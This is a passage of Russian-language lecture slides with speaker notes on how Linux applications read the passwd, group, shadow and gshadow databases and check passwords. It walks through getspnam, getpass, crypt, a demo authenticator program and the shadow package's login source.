**Перебор всех групп:**

<CodeSnippet src="snippets/grp-enum.h" title="grp.h" tag="glibc 2.43" />

</div>
<div class="mt-2 text-xs">

- <Man p="getgrnam(3)" /> – запись группы по названию;
- <Man p="getgrgid(3)" /> – по идентификатору GID;
- те же соглашения: статический буфер, `NULL` – записи нет.

</div>
<div class="mt-2 text-xs">

- <Man p="getgrent(3)" /> – очередная запись `struct group`, `NULL` в конце;
- `setgrent` / `endgrent` – перемотка и закрытие базы;
- вызовы `passwd` и `group` независимы: вложенный перебор групп внутри
  перебора пользователей допустим (демо 10).

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Для многопоточных программ также предусмотрены <b>реентерабельные варианты</b>
<code>getgrnam_r</code>, <code>getgrgid_r</code> и др.
</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Единообразие интерфейса</b> – приём проектирования libc: интерфейсы пары
<code>get*nam</code>/<code>get*id</code> и тройки <code>set*ent</code>/<code>get*ent</code>/<code>end*ent</code>
одинаковы для <code>passwd</code>, <code>group</code> и, как увидим далее, <code>shadow</code> (там поиск – только по имени).
</div>

<Refs ids="man-getgrnam man-getgrent glibc-source kerrisk-tlpi" />

<!--
Интерфейс групп полностью симметричен: getgrnam/getgrgid – точечный поиск, триада
set/get/endgrent – перебор. Стоит проговорить системность: единые соглашения об
именовании и поведении (статический буфер, NULL как «нет записи»/«конец базы»)
повторяются для всех трёх баз – выучив одну, программист знает все. Деталь, которой
воспользуемся в демо: библиотека держит отдельные курсоры для passwd и group, поэтому
внутри цикла getpwent можно безопасно гонять полный цикл getgrent – именно так демо 10
собирает вторичные группы каждого пользователя.
-->

---

# Демо 10: перебор всех пользователей и групп

<div class="grid grid-cols-[1fr_1.05fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/demo10-main.c" title="10-enum-accounts.c" tag="демо 10" fontSize="0.48rem">
  <TCallout :line="8" :col="5" :span="11" :n="1" />
  <TCallout :line="9" :col="11" :span="27" :n="2" />
  <TCallout :line="15" :col="5" :span="11" :n="3" />
</CodeSnippet>

</div>
<div>

<CodeSnippet src="snippets/demo10-supp.c" title="10-enum-accounts.c" tag="демо 10" fontSize="0.48rem">
  <TCallout :line="8" :col="11" :span="27" :n="4" />
  <TCallout :line="9" :col="27" :span="10" :n="5" />
</CodeSnippet>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем программу:</b>
<div class="grid grid-cols-2 gap-x-6 gap-y-1 mt-1">
<div><span class="co-ball">1</span> открытие базы учётных записей</div>
<div><span class="co-ball">4</span> для каждого пользователя – полный проход по группам</div>
<div><span class="co-ball">2</span> цикл до <code>NULL</code>: чтение записей из <code>struct passwd</code></div>
<div><span class="co-ball">5</span> поиск имени в массиве членов <code>gr_mem</code></div>
<div><span class="co-ball">3</span> закрытие базы по завершении</div>
</div>
</div>

<div class="w-1/2 mt-2">
<TerminalCapture src="captures/10-enum-accounts.txt" section="Сборка" title="demo 10 · сборка" fontSize="0.5rem" />
</div>

<SrcRef>
Программа целиком – <code>demos/10-enum-accounts.c</code>; сборка обычным
<code>gcc</code>, дополнительных библиотек не требуется. Вторая половина
<code>main</code> – такой же цикл <code>getgrent</code> по группам.
</SrcRef>

<!--
Код демо: слева main – заголовок таблицы, триада setpwent/getpwent/endpwent и печать
полей struct passwd (имя, UID, GID первичной группы, оболочка); справа – функция
вторичных групп: на каждого пользователя полный перебор групп getgrent с поиском имени
в NULL-терминированном массиве gr_mem (двойной цикл: группы, затем члены). Это прямое
применение всех шести функций и обеих структур с двух предыдущих слайдов. Подчеркнуть:
никакого ручного разбора «:» – только API; и независимость курсоров passwd/group,
позволяющая вложенный перебор. Сборка – обычный gcc без внешних библиотек.
-->

---

# Демо 10: список пользователей и групп

<div class="grid grid-cols-[1.18fr_1fr] gap-4 mt-1 items-start">
<div>

<TerminalCapture src="captures/10-enum-accounts.txt" section="Пользователи" title="demo 10 · вывод, часть 1: пользователи" fontSize="0.44rem">
  <TCallout :line="2" :col="20" :span="9" :n="1" />
  <TCallout :line="22" :col="49" :span="7" :n="2" />
</TerminalCapture>

</div>
<div>

<TerminalCapture src="captures/10-enum-accounts.txt" section="Группы" title="demo 10 · вывод, часть 2: группы" fontSize="0.44rem" padBottom="4.5em">
  <TCallout :line="20" :col="25" :span="9" :n="3" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 px-2 py-1 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-0.5 space-y-0.5">
<div><span class="co-ball">1</span> UID и GID – числовые поля <code>pw_uid</code>/<code>pw_gid</code></div>
<div><span class="co-ball">2</span> вторичные группы <code>bob</code> собраны из массивов <code>gr_mem</code></div>
<div><span class="co-ball">3</span> и наоборот: члены <code>project</code> – его <code>gr_mem</code></div>
</div>
</div>

<v-click>

<div class="mt-1 px-2 py-1 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> отношения «пользователь → группы» и «группа → члены» задаются одним и тем же набором данных.
</div>

</v-click>

<SrcRef>
См. <code>demos/10-enum-accounts.sh</code>; показаны не все системные пользователи и группы.
</SrcRef>

<!--
Результат демо: слева записи сервера Ubuntu 26.04 – от root до наших
bob/carol/alice; хорошо видны диапазоны UID из раздела 4.2 (системные до 1000, люди –
с 1000) и «запрещающая» оболочка nologin у псевдопользователей (раздел 2.2). Колонка
SUPPLEMENTARY – результат перебора групп: у bob – project, у alice – adm и project,
у carol пусто. Справа таблица групп: у project в gr_mem – bob и alice (вторичные
члены), а одноимённые первичные группы пользователей пусты – первичное членство
хранится в passwd, что мы обсуждали в разделе 2.3. Часть системных записей
в обеих таблицах сокращена многоточием при курировании захвата.
-->

---
layout: section
---

# 5. Идентификация и аутентификация в приложениях

<SectionTOC prefix="5" :current="2" :items="[
  'Чтение учётных записей: passwd и group',
  'Чтение теневых файлов: shadow и gshadow',
  'Запрос и проверка пароля: getpass и crypt',
  'Примеры: утилиты login и passwd',
]" />

---

# Чтение хешей паролей: `struct spwd`

<div>

Хеш пароля пользователя и информация об устаревании пароля (строки `/etc/shadow`, раздел 3.2) 
представлены полями структуры `struct spwd` из заголовочного файла `<shadow.h>`.

</div>

<div class="grid grid-cols-[1.08fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/spwd-struct.h" title="shadow.h" tag="glibc 2.43">
  <TCallout :line="5" :col="5" :span="14" :n="2" />
  <TCallout :line="6" :col="5" :span="19" :rows="4" :n="3" />
</CodeSnippet>

</div>
<div>

<FieldRecord size="0.72rem" legendSize="0.72rem" :cols="1"
  :fields="['bob', { t: '$y$j9T$Vm…', hot: true }, '20755', '0', '99999', '7', '', '', '']"
  :legend="[
    '`sp_namp` – имя пользователя',
    { t: '`sp_pwdp` – хеш пароля (`&quot;!&quot;`/`&quot;*&quot;` – пароль не задан)', hot: true },
    '`sp_lstchg` – последняя смена, дней от 01.01.1970',
    '`sp_min` – минимум дней между сменами',
    '`sp_max` – максимальный срок действия',
    '`sp_warn` – за сколько дней предупреждать',
    '`sp_inact` – дней неактивности (пусто → −1)',
    '`sp_expire` – день истечения записи (пусто → −1)',
    '`sp_flag` – зарезервировано',
  ]"
/>

</div>
</div>

<div class="mt-2 text-xs">
<div><span class="co-ball">2</span> хранится полная запись в формате <code>$алгоритм$параметры$соль$хеш</code> (раздел 3.3)</div>
<div><span class="co-ball">3</span> поля политики устаревания (раздел 3.4) заданы типом
<code>long int</code>; пустые поля строки теневого файла libc возвращает как <code>−1</code></div>
</div>

<div class="text-xs opacity-70 mt-2">
glibc 2.43: <a href="https://sourceware.org/git/?p=glibc.git;a=blob;f=nss/shadow.h;hb=glibc-2.43#l43">nss/shadow.h#l43</a>.
</div>

<Refs ids="man-getspnam man-shadow glibc-source" />

<!--
Третья структура – spwd, девять полей строки shadow один к одному. Два акцента.
Первый: sp_pwdp – в отличие от pw_passwd это настоящий хеш целиком, со всеми
компонентами формата $y$... из раздела 3.3; именно его программа передаст crypt как
setting. Второй: вся политика устаревания из chage (раздел 3.4) доступна программе
числами – дни от эпохи (sp_lstchg = 20755 – день задания пароля), интервалы min/max,
предупреждение warn; пустые поля (inact, expire) превращаются в −1, что нужно явно
обрабатывать. Таким образом программа может не только проверять пароль, но и сама
реализовывать проверку его срока действия – как это делает login.
-->

---

# `getspnam`: чтение `shadow` требует привилегий

<div class="grid grid-cols-2 gap-x-4 mt-1 items-start">
<div>

**Поиск одной записи** – только по имени (UID в `shadow` нет):

<CodeSnippet src="snippets/spwd-lookup.h" title="shadow.h" tag="glibc 2.43" fontSize="0.5rem" />

</div>
<div>

**Перебор всех записей:**

<CodeSnippet src="snippets/spwd-enum.h" title="shadow.h" tag="glibc 2.43" fontSize="0.5rem" />

</div>
<div class="mt-2 text-xs">

- <Man p="getspnam(3)" /> – теневая запись по имени пользователя;
- поиск по UID – двухшаговый: имя даёт <Man p="getpwuid(3)" /> (раздел 5.1),
  затем по нему вызывается `getspnam`;
- `NULL` означает и «записи нет», и «нет доступа»: различать
  следует по `errno == EACCES` (надёжно – лишь при `shadow: files`).

</div>
<div class="mt-2 text-xs">

- <Man p="getspent(3)" /> / `setspent` / `endspent` – также переборная тройка;
- для многопоточных программ – реентерабельные варианты
  `getspnam_r`, `getspent_r` и др. (аналогично функциям чтения пользователей и групп).

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-red-500 bg-red-500/10 text-xs">
<b>Главное отличие от <code>passwd</code> и <code>group</code>:</b> файл
<code>/etc/shadow</code> доступен для чтения только root и группе <code>shadow</code>
(раздел 3.2), обычному процессу <code>getspnam</code> возвращает <code>NULL</code>: при
<code>shadow: files</code> – с <code>errno = EACCES</code>; в Ubuntu Server (<code>shadow: files systemd</code>) отказ
первого источника скрыт ответом следующего, и <code>errno</code> его не отражает (раздел 6.3). Программа проверки пароля
обязана быть привилегированной – отсюда setuid-бит у <Man p="passwd(1)" />
и <Man p="su(1)" /> (раздел 2.4).
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Семейство <code>getsp*</code> – <b>не POSIX</b>: это расширение, восходящее к
System V R4 и закреплённое в glibc; в случае написания переносимого кода места 
их использования необходимо обрамлять директивами условной компиляции.
</div>

<Refs ids="man-getspnam glibc-source kerrisk-tlpi" />

<!--
Интерфейс shadow сохраняет форму (getspnam + триада перебора; поиска по UID нет – в
shadow нет числовых идентификаторов), но меняет условия доступа. Права 640
root:shadow на файле (раздел 3.2) превращаются для программы в EACCES из getspnam;
важно, что NULL здесь двузначен – «нет записи» и «нет прав» различаются только по
errno, его нужно обнулять перед вызовом. Оговорка для установленного сервера Ubuntu:
там shadow читается как files systemd, после отказа files (EACCES) поиск продолжается,
systemd отвечает «нет записи» – и вызывающий получает NULL с errno = 0. Полагаться на
EACCES нельзя: это покажет демо 11. Поиск по UID двухшаговый, потому что в
самом shadow числовых идентификаторов нет: сначала getpwuid даёт имя, затем getspnam –
теневую запись. Прямое следствие для архитектуры: любая
программа, проверяющая пароли сама, должна работать с привилегиями – вот зачем
setuid-бит на passwd(1) (демо 03) и почему пароль у su спрашивает привилегированный
код. Семейство нестандартное – POSIX его не описывает, но в Linux оно есть со времён
внедрения shadow. Для gshadow есть зеркальный <gshadow.h> – следующий слайд.
-->

---

# Чтение `gshadow`: `struct sgrp` и функции `getsg*`

<div>

Аутентифицирующая информация о группах хранится в `/etc/gshadow` (раздел 3.2): 
его записи представляет структура `struct sgrp` из заголовочного файла `<gshadow.h>`, 
а функции доступа повторяют интерфейс `shadow`.

</div>

<div class="grid grid-cols-[1.05fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/sgrp-struct.h" title="gshadow.h" tag="glibc 2.43">
  <TCallout :line="5" :col="5" :span="16" :n="5" />
  <TCallout :line="6" :col="5" :span="14" :rows="2" :n="6" />
</CodeSnippet>

<CodeSnippet class="mt-2" src="snippets/sgrp-funcs.h" title="gshadow.h" tag="glibc 2.43" fontSize="0.5rem" />

</div>
<div>

<FieldRecord size="0.72rem" legendSize="0.72rem" :cols="1"
  :fields="['project', { t: '!', hot: true }, '', 'bob,alice']"
  :legend="[
    '`sg_namp` – название группы',
    { t: '`sg_passwd` – хеш пароля группы (`&quot;!&quot;`/`&quot;*&quot;` – пароль не задан)', hot: true },
    '`sg_adm` – администраторы группы (массив строк)',
    '`sg_mem` – члены группы (массив строк, аналогично `gr_mem`)',
  ]"
/>

<div class="mt-2 text-xs">
<div><span class="co-ball">5</span> хранится полная запись в формате <code>$алгоритм$параметры$соль$хеш</code> (раздел 3.3)</div>
<div><span class="co-ball">6</span> списки администраторов и членов – массивы строк,
завершены указателем <code>NULL</code></div>
</div>

</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Интерфейс аналогичен <code>shadow</code>: <code>getsgnam</code> – чтение записи по названию
группы, тройка <code>setsgent</code>/<code>getsgent</code>/<code>endsgent</code> –
перебор групп, для многопоточных приложений определены реентерабельные варианты <code>getsgnam_r</code> и др.; функции – не часть стандарта POSIX.<br/>
Права доступа аналогичны (<code>640 root:shadow</code>): без привилегий чтение возвращает <code>NULL</code> (<code>EACCES</code> – лишь при источнике <code>files</code>).
</div>

<div class="text-xs opacity-70 mt-2">
glibc 2.43: <a href="https://sourceware.org/git/?p=glibc.git;a=blob;f=nss/gshadow.h;hb=glibc-2.43#l36">nss/gshadow.h#l36</a>.
</div>

<Refs ids="man-gshadow man-gpasswd glibc-source" />

<!--
Четвёртая и последняя пара «структура + функции» – gshadow. Четыре поля строки
/etc/gshadow (раздел 3.2) один к одному ложатся в struct sgrp: название, пароль
группы, администраторы, члены. Акценты. Первый: sg_passwd – не признак «x», а само
поле пароля; в типовой системе там «!» – пароль группы не задан, и newgrp пускает
только членов. Второй: sg_adm и sg_mem – такие же NULL-терминированные массивы строк,
как gr_mem. Функции предсказуемы по общей схеме именования: getsgnam – точечный поиск
(по названию; числовых идентификаторов в gshadow, как и в shadow, нет), тройка
set/get/endsgent – перебор. Ограничения тоже наследуются от shadow: файл 640
root:shadow, поэтому без привилегий – EACCES; в POSIX семейства нет, это расширение
glibc. Отдельных man-страниц у getsg* нет – поведение описано в gshadow(5).
-->

---
layout: section
---

# 5. Идентификация и аутентификация в приложениях

<SectionTOC prefix="5" :current="3" :items="[
  'Чтение учётных записей: passwd и group',
  'Чтение теневых файлов: shadow и gshadow',
  'Запрос и проверка пароля: getpass и crypt',
  'Примеры: утилиты login и passwd',
]" />

---

# Запрос пароля: `getpass` и `readpassphrase`

<div class="grid grid-cols-2 gap-x-4 mt-1 items-start">
<div>

**Классика** – чтение с терминала без отображения ввода:

<CodeSnippet src="snippets/unistd-getpass.h" title="unistd.h" tag="glibc 2.43" fontSize="0.5rem" />

</div>
<div>

**Современная замена** из OpenBSD (в Linux – **libbsd**):

<CodeSnippet src="snippets/readpassphrase.h" title="bsd/readpassphrase.h" tag="libbsd 0.12.2" fontSize="0.5rem" />

</div>
<div class="mt-2 text-xs">

- <Man p="getpass(3)" /> печатает приглашение и читает строку с <code>/dev/tty</code>,
  **отключив эхо** терминала;
- возвращает указатель на статический буфер – после проверки открытый пароль
  следует стереть (<code>explicit_bzero</code>);
- формально объявлена устаревшей (исключена из POSIX), но в glibc
  сохраняется и остаётся наглядной для учебного кода.

</div>
<div class="mt-2 text-xs">

- <DebianMan p="readpassphrase(3bsd)" pkg="libbsd-dev" /> устраняет главные недостатки
  `getpass`: **буфер и его размер задаёт вызывающий** – нет общего статического
  буфера фиксированной длины;
- поведением управляют флаги: `RPP_ECHO_OFF` – без эха (умолчание),
  `RPP_REQUIRE_TTY` – отказ без терминала, `RPP_STDIN` – чтение из `stdin`;
- при сигналах корректно восстанавливает состояние терминала;
- подключение – заголовок `<bsd/readpassphrase.h>` и `-lbsd`.

</div>
</div>

<div class="text-xs opacity-70 mt-2">
glibc 2.43: <a href="https://sourceware.org/git/?p=glibc.git;a=blob;f=posix/unistd.h;hb=glibc-2.43#l981">posix/unistd.h#l981</a> ·
libbsd 0.12.2: <a href="https://gitlab.freedesktop.org/libbsd/libbsd/-/blob/0.12.2/include/bsd/readpassphrase.h#L42">include/bsd/readpassphrase.h#L42</a>.
</div>

<Refs ids="man-getpass man-readpassphrase libbsd-source kerrisk-tlpi" />

<!--
Первый кирпичик аутентификации – запрос пароля так, чтобы он не появился на экране.
getpass решает задачу прямолинейно: открывает /dev/tty, выключает эхо через termios,
читает строку, возвращает эхо назад. Из POSIX функцию исключили за два врождённых
дефекта – статический буфер и отсутствие контроля длины, – но для понимания механизма
она идеальна, поэтому в учебном коде мы пользуемся ею. Промышленная замена –
readpassphrase из OpenBSD, на Linux доступная из libbsd (в Ubuntu 26.04 – 0.12.2):
вызывающий передаёт собственный буфер и его размер, флаги задают режим (RPP_ECHO_OFF
по умолчанию; RPP_REQUIRE_TTY – отказаться работать без терминала, защита от запуска
с перенаправленным вводом; RPP_STDIN – наоборот, читать из stdin для скриптов), а при
получении сигнала функция аккуратно восстанавливает состояние терминала, чтобы эхо не
осталось выключенным. Прототип без имён параметров – дословный заголовок libbsd:
prompt, buf, bufsiz, flags.
-->

---

# Проверка пароля: функция `crypt`

<div>

Проверка пароля выполняется путём повторного хеширования (как показано в демо 05).

</div>

<div class="grid grid-cols-[1.15fr_1fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/crypt-proto.h" title="crypt.h" tag="libxcrypt 4.5.1" fontSize="0.5rem">
  <TCallout :line="5" :col="4" :span="40" :n="2" />
  <TCallout :line="13" :col="14" :span="5" :n="1" />
</CodeSnippet>

</div>
<div>

<div class="mt-2 text-xs">
<div><span class="co-ball">1</span> <code>crypt(фраза, setting)</code>: в качестве
<em>setting</em> передают <b>хранимый хеш целиком</b> – из него берутся алгоритм,
параметры и соль (раздел 3.3)</div>
<div class="mt-1"><span class="co-ball">2</span> по соглашению результат хеширования 
полностью совпадает с <em>setting</em> ⇔ фраза совпала с исходным паролем – проверка
сводится к <code>strcmp</code></div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
В современных дистрибутивах <code>crypt</code> реализует отдельная библиотека
<b>libxcrypt</b> (Ubuntu 26.04 – v4.5.1): все схемы от DES до yescrypt;
подключение – <code>-lcrypt</code>, потокобезопасный вариант – <code>crypt_r</code>.
</div>

</div>
</div>

<div class="text-xs opacity-70 mt-2">
libxcrypt v4.5.1: <a href="https://github.com/besser82/libxcrypt/blob/v4.5.1/lib/crypt.h.in#L61">lib/crypt.h.in#L61</a>.
</div>

<Refs ids="man-crypt3 libxcrypt-source kerrisk-tlpi" />

<!--
Второй кирпичик – собственно проверка. crypt – та самая односторонняя функция из
раздела 3.3, теперь со стороны программы: передаём открытую фразу и хранимый хеш как
setting; библиотека сама извлекает из него префикс алгоритма, параметры и соль и
повторяет вычисление. Дословный комментарий libxcrypt формулирует контракт: результат
равен setting тогда и только тогда, когда фраза та же – значит, аутентификация
сводится к строковому сравнению. Исторически crypt жила в glibc; ныне это libxcrypt
(-lcrypt), один интерфейс от DES до yescrypt.
-->

---

# Демо 11: программа-аутентификатор `pwcheck`

<div class="grid grid-cols-[1fr_1.02fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/demo11-lookup.c" title="11-password-auth.c" tag="демо 11" fontSize="0.45rem">
  <TCallout :line="4" :col="11" :span="17" :n="1" />
  <TCallout :line="11" :col="12" :span="17" :n="2" />
  <TCallout :line="17" :col="9" :span="31" :n="3" />
</CodeSnippet>

</div>
<div>

<CodeSnippet src="snippets/demo11-verify.c" title="11-password-auth.c" tag="демо 11" fontSize="0.45rem">
  <TCallout :line="1" :col="16" :span="21" :n="4" />
  <TCallout :line="5" :col="17" :span="31" :n="5" />
  <TCallout :line="6" :col="5" :span="42" :n="6" />
  <TCallout :line="12" :col="9" :span="33" :n="7" />
</CodeSnippet>

</div>
</div>

<div class="mt-1 px-2 py-0.5 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем программу:</b>
<div class="grid grid-cols-2 gap-x-7 gap-y-0.5">
<div><span class="co-ball">1</span> идентификация: имя пользователя → запись <code>passwd</code></div>
<div><span class="co-ball">4</span> запрос пароля пользователя без эха</div>
<div><span class="co-ball">2</span> чтение записи из теневого файла паролей; <code>EACCES</code> – нет привилегий</div>
<div><span class="co-ball">5</span> вычисление хеша введённого пользователем пароля, алгоритмы и соль передаются вторым аргументом <em>setting</em></div>
<div><span class="co-ball">3</span> сохранение хеша из <code>shadow</code> в <code>pwd</code> </div>
<div><span class="co-ball">6</span> уничтожение введённого пароля – сразу как только возможно</div>
<div style="grid-column: 2"><span class="co-ball">7</span> аутентификация = сравнение строк</div>
</div>
</div>

<div class="w-1/2 mt-1">
<TerminalCapture src="captures/11-password-auth.txt" section="Сборка" title="demo 11 · сборка" fontSize="0.5rem" />
</div>

<SrcRef>
Полный текст – <code>demos/11-password-auth.c</code> (см. также листинг 8-2 у Керриска);
<code>-lcrypt</code> подключает libxcrypt. Сразу после вычисления хеша открытый пароль
стирается из памяти (<code>explicit_bzero</code>).
</SrcRef>

<!--
Сборка всего раздела в одну программу – учебный аналог login по листингу 8-2 TLPI.
Слева этап идентификации: getpwnam по argv[1] (нет записи – отказ), затем getspnam;
отличаем отсутствие привилегий (EACCES) и подменяем pw_passwd настоящим хешем
sp_pwdp. Справа аутентификация: getpass запрашивает пароль без эха, crypt хеширует
его с хранимым setting, explicit_bzero немедленно стирает открытый текст (компилятор
не вправе выбросить этот вызов, в отличие от memset), strcmp решает исход. Код
возврата различает три случая: успех, неверный пароль, ошибка окружения. -lcrypt –
потому что crypt давно вынесена из glibc в libxcrypt.
-->

---

# Демо 11: программа-аутентификатор `pwcheck`

<div class="grid grid-cols-[1.05fr_1fr] gap-4 mt-1 items-start">
<div>

<TerminalCapture src="captures/11-password-auth.txt" section="Верный и неверный пароль" title="demo 11 · сеанс root" fontSize="0.52rem">
  <TCallout :line="3" :col="1" :span="36" :n="1" />
  <TCallout :line="7" :col="1" :span="13" :n="2" />
  <TCallout :line="10" :col="1" :span="21" :n="3" />
</TerminalCapture>

<TerminalCapture class="mt-2" src="captures/11-password-auth.txt" section="Без привилегий" title="demo 11 · сеанс bob" fontSize="0.46rem">
  <TCallout :line="4" :col="1" :span="10" :n="4" />
  <TCallout :line="7" :col="17" :span="13" :n="5" />
  <TCallout :line="10" :col="1" :span="13" :n="6" />
  <TCallout :line="14" :col="1" :span="33" :n="7" />
</TerminalCapture>

</div>
<div>

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1">
<div><span class="co-ball">1</span> верный пароль: хеш введённого пароля пользователя совпадает с хранимым</div>
<div><span class="co-ball">2</span> неверный пароль: вычисленный хеш не совпал с хранимым</div>
<div><span class="co-ball">3</span> пользователь mallory не найден (отказ на этапе идентификации)</div>
<div><span class="co-ball">4</span> bob не может читать <code>/etc/shadow</code>: права <code>640 root:shadow</code></div>
<div><span class="co-ball">5</span> на сервере базу <code>shadow</code> обслуживают два источника</div>
<div><span class="co-ball">6</span> отказ <code>files</code> скрыт: <code>systemd</code> отвечает «нет записи», <code>errno</code> ≠ <code>EACCES</code> – программа спрашивает пароль и отказывает</div>
<div><span class="co-ball">7</span> только <code>files</code>: <code>getspnam</code> → <code>EACCES</code>, причина отказа названа</div>
</div>
</div>

</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> проверка пароля – привилегированная операция, т.к. она требует чтения
<code>/etc/shadow</code>. Непривилегированным программам требуются 
либо setuid-посредники (<code>su</code>, <code>passwd</code>), либо сервис
аутентификации, к которому мы придём в лекции 3.
</div>

</v-click>

<SrcRef>
См. <code>demos/11-password-auth.sh</code>. Пароль примера: <code>Lab-Demo-42!</code>.
</SrcRef>

<!--
Прогон демо. Сеанс root: верный пароль bob – хеш ввода совпал с хранимым, UID=1001
получен из записи passwd; неверный – Access denied при том же коде программы; имя,
которого нет, отсекается ещё getpwnam – наглядная граница идентификации и
аутентификации (ГОСТ Р 58833-2020, раздел 1). Сеанс bob: та же программа без
привилегий хеш прочитать не может – ls -l показывает причину, 640 root:shadow. Но на
установленном сервере (shadow: files systemd) отказ files маскируется ответом источника
systemd, getspnam возвращает NULL с errno = 0, и программа, не узнав об отказе, честно
спрашивает пароль и отвечает Access denied. Только оставив один источник files, видим
классическую картину TLPI – EACCES и осмысленное сообщение. Практический урок: в
результате по-прежнему отказ, но полагаться на errno для диагностики нельзя.
Вывод замыкает линию раздела: раз хеши защищены, проверить пароль может только
привилегированный код; обычным программам нужен посредник – setuid-утилиты (раздел
2.4) или системный сервис аутентификации, разговор о котором (PAM) начнётся в
лекции 3.
-->

---
layout: section
---

# 5. Идентификация и аутентификация в приложениях

<SectionTOC prefix="5" :current="4" :items="[
  'Чтение учётных записей: passwd и group',
  'Чтение теневых файлов: shadow и gshadow',
  'Запрос и проверка пароля: getpass и crypt',
  'Примеры: утилиты login и passwd',
]" />

---

# `login`: поиск учётной записи пользователя

<div>

Вход в систему выполняет утилита `login`: в Ubuntu 26.04 штатный `/usr/bin/login` собран
из пакета **util-linux** (v2.41), где идентификация и аутентификация целиком делегированы
подсистеме PAM (лекция 3).<br/>
Классическую реализацию рассмотрим по версии `login` из пакета **shadow** 4.17.4.

</div>

<div class="grid grid-cols-[1.15fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/login-user-lookup.c" title="src/login.c" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="3" :col="17" :span="27" :n="1" />
  <TCallout :line="5" :col="25" :rows="2" :span="21" :n="2" />
  <TCallout :line="8" :col="25" :span="29" :n="3" />
  <TCallout :line="15" :col="25" :rows="2" :span="33" :n="4" />
</CodeSnippet>

</div>
<div>

<div class="text-xs space-y-2">
<div><span class="co-ball">1</span> ищется соответствующая введённому имени пользователя запись 
<code>struct passwd</code>; <code>xgetpwnam</code> – обёртка пакета shadow над
<Man p="getpwnam(3)" />, копирующая структуру из статического буфера</div>
<div><span class="co-ball">2</span> если запись отсутствует, в качестве результата аутентификации 
будет возвращена ошибка, однако <b>диалог продолжается и проверка пароля выполняется</b> – для 
противодействия атакам типа перебора пользователей (<i>user enumeration</i> / <i>account discovery</i>, 
<MitreAttack t="T1087" />)</div>
<div><span class="co-ball">3</span> поле пароля сохраняется (сейчас оно <i>должно быть</i> равно 
<code>&quot;x&quot;</code>)</div>
<div><span class="co-ball">4</span> выполняется проверка особых значений:
<code>!</code> – запись заблокирована,
<code>*</code> – вход по паролю невозможен; сравнение хешей даже не начнётся</div>
</div>

</div>
</div>

<div class="text-xs opacity-70 mt-2">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/login.c#L845">src/login.c#L845</a>
(ветвь сборки без PAM).
</div>

<Refs ids="shadow-maint kerrisk-tlpi" />

<!--
От учебной программы – к настоящей. Сначала о выборе источника: штатный login Ubuntu
26.04 собирается из util-linux, и там весь диалог аутентификации – вызовы PAM
(login-utils/login.c включает security/pam_appl.h безусловно, ветви с crypt в коде
нет), поэтому классическую последовательность разбираем по пакету shadow – его версия
4.17.4 совпадает с установленной в Ubuntu (из него собран passwd). Показана ветвь
login без PAM из shadow 4.17.4:
исторически именно так входили в Unix-системы, и эта ветвь жива для систем без PAM.
Последовательность в точности как в демо 11: имя → xgetpwnam (внутренняя обёртка
getpwnam, копирующая запись – у библиотек статический буфер, а login обращается к базе
не раз). Два поучительных приёма вокруг. Первый: отказ не прерывает диалог – login
всё равно спросит пароль, чтобы по поведению нельзя было понять, существует ли имя
(борьба с перечислением пользователей). Второй: до криптографии проверяются
административные значения поля пароля – блокировка «!» (раздел 3.4) и «*»; механизм
блокировки учётной записи реализован именно здесь, в логике приложения.
-->

---

# `login`: проверка введённого пароля

<div class="grid grid-cols-[1.15fr_1fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/login-shadow-auth.c" title="src/login.c" tag="shadow 4.17.4" fontSize="0.42rem">
  <TCallout :line="6" :col="25" :span="68" :rows="10" :n="1" />
  <TCallout :line="18" :col="17" :span="47" :n="2" />
  <TCallout :line="19" :col="25" :span="28" :n="3" />
  <TCallout :line="21" :col="33" :span="28" :n="4" />
  <TCallout :line="27" :col="17" :span="40" :n="5" />
  <TCallout :line="31" :col="17" :rows="2" :span="49" :n="6" />
</CodeSnippet>

</div>
<div>

<div class="text-xs space-y-2">
<div><span class="co-ball">1</span> пустая строка в поле пароля означает вход
<b>без проверки</b>: <code>pw_auth</code> при пустом хеше сразу возвращает успех,
не запрашивая пароль, – введённая пользователем строка роли не играет. Такой вход
ограничивается заранее: при <code>PREVENT_NO_AUTH</code> = <code>yes</code>
он запрещён всем, при значении по умолчанию <code>superuser</code> – только root</div>
<div><span class="co-ball">2</span> если хеш пароля не хранится в <code>/etc/passwd</code>
(в поле – значение <code>&quot;x&quot;</code>, макрос <code>SHADOW_PASSWD_STRING</code>),
читается теневой файл паролей</div>
<div><span class="co-ball">3</span> <code>xgetspnam</code> читает запись
<code>struct spwd</code>: <code>login</code> работает с привилегиями root,
<code>/etc/shadow</code> доступен ему на чтение</div>
<div><span class="co-ball">4</span> сохраняется хеш из <code>sp_pwdp</code></div>
<div><span class="co-ball">5</span> процедура проверки пароля вынесена в функцию
<code>pw_auth</code></div>
<div><span class="co-ball">6</span> неуспешная попытка входа в систему фиксируется в системном журнале</div>
</div>

</div>
</div>

